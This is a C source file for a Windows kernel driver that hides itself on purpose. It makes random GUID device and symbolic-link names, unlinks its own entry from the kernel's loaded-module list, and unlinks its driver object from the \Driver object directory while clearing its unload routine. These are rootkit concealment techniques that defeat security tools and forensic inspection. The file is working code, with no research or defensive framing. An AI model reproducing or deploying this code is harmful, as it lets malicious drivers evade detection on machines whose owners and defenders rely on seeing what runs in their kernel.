#include "stealth.h"

UNICODE_STRING g_DeviceName, g_SymLink, g_DeviceBase;
static WCHAR s_devBuf[64], s_linkBuf[64], s_baseBuf[48];
static ULONG s_rng;

static ULONG StNib(VOID) { s_rng = s_rng * 1103515245u + 12345u; return (s_rng >> 16) & 0xFu; }
static WCHAR StHex(ULONG v) { return (WCHAR)(v < 10 ? (L'0' + v) : (L'A' + (v - 10))); }

NTSTATUS StInitNames(VOID)
{
    static const UCHAR g[] = { 8, 4, 4, 4, 12 };
    ULONG pos = 0, k;
    s_rng = BUILD_SEED;

    RtlCopyMemory(s_devBuf, L"\\Device\\{", 9 * sizeof(WCHAR));
    pos = 9;
    for (k = 0; k < (ULONG)RTL_NUMBER_OF(g); k++) {
        ULONG i;
        if (k) s_devBuf[pos++] = L'-';
        for (i = 0; i < g[k]; i++) s_devBuf[pos++] = StHex(StNib());
    }
    s_devBuf[pos++] = L'}';
    s_devBuf[pos] = 0;

    RtlCopyMemory(s_baseBuf, s_devBuf + 9, ((SIZE_T)pos - 10) * sizeof(WCHAR));
    s_baseBuf[pos - 10] = 0;

    RtlCopyMemory(s_linkBuf, L"\\??\\{", 5 * sizeof(WCHAR));
    RtlCopyMemory(s_linkBuf + 5, s_baseBuf, ((SIZE_T)pos - 9) * sizeof(WCHAR));

    RtlInitUnicodeString(&g_DeviceName, s_devBuf);
    RtlInitUnicodeString(&g_SymLink, s_linkBuf);
    RtlInitUnicodeString(&g_DeviceBase, s_baseBuf);
    return STATUS_SUCCESS;
}

typedef struct _ST_LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} ST_LDR_DATA_TABLE_ENTRY, *PST_LDR_DATA_TABLE_ENTRY;

extern PLIST_ENTRY PsLoadedModuleList;

VOID StHideModule(PDRIVER_OBJECT DriverObject)
{
    PKLDR_DATA_TABLE_ENTRY e = (PKLDR_DATA_TABLE_ENTRY)DriverObject->DriverSection;
    if (!e) return;
    __try {
        RemoveEntryList(&e->InLoadOrderLinks);
    } __except (EXCEPTION_EXECUTE_HANDLER) { }
}

typedef struct _ST_ODIR_ENTRY { struct _ST_ODIR_ENTRY *ChainLink; PVOID Object; ULONG_PTR HashValue; } ST_ODIR_ENTRY, *PST_ODIR_ENTRY;
typedef struct _ST_ODIR { PST_ODIR_ENTRY HashBuckets[37]; EX_PUSH_LOCK Lock; } ST_ODIR, *PST_ODIR;
typedef struct _ST_OHDR_NAME_INFO { PVOID Directory; UNICODE_STRING Name; ULONG_PTR QueryReferences; } ST_OHDR_NAME_INFO, *PST_OHDR_NAME_INFO;

#ifndef OBJ_KERNEL_HANDLE
#define OBJ_KERNEL_HANDLE 0x00000200L
#endif

NTSYSAPI NTSTATUS NTAPI ObOpenObjectByName(
    POBJECT_ATTRIBUTES ObjectAttributes,
    POBJECT_TYPE ObjectType,
    KPROCESSOR_MODE AccessMode,
    PACCESS_STATE AccessState,
    ACCESS_MASK DesiredAccess,
    PVOID ParseContext,
    PHANDLE Handle
);

VOID StHideDriverObject(PDRIVER_OBJECT DriverObject)
{
    UNICODE_STRING dn;
    OBJECT_ATTRIBUTES oa;
    HANDLE h = NULL;
    PVOID dir = NULL;
    PST_ODIR od;
    ULONG b;

    if (!DriverObject) return;
    RtlInitUnicodeString(&dn, L"\\Driver");
    InitializeObjectAttributes(&oa, &dn, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    if (!NT_SUCCESS(ObOpenObjectByName(&oa, NULL, KernelMode, NULL, 0, NULL, &h))) return;
    if (!NT_SUCCESS(ObReferenceObjectByHandle(h, 0, NULL, KernelMode, &dir, NULL))) { ZwClose(h); return; }
    ZwClose(h);

    __try {
        od = (PST_ODIR)dir;
        for (b = 0; b < 37; b++) {
            PST_ODIR_ENTRY *link = &od->HashBuckets[b];
            while (*link) {
                PST_ODIR_ENTRY e = *link;
                PST_OHDR_NAME_INFO ni = (PST_OHDR_NAME_INFO)((PUCHAR)e->Object - sizeof(ST_OHDR_NAME_INFO));
                if (e->Object == (PVOID)DriverObject ||
                    (ni->Name.Buffer && ni->Name.Length == g_DeviceBase.Length &&
                     RtlEqualUnicodeString(&ni->Name, &g_DeviceBase, TRUE))) {
                    *link = e->ChainLink;
                    DriverObject->DriverUnload = NULL;
                    ObDereferenceObject(dir);
                    return;
                }
                link = &e->ChainLink;
            }
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) { }
    ObDereferenceObject(dir);
}
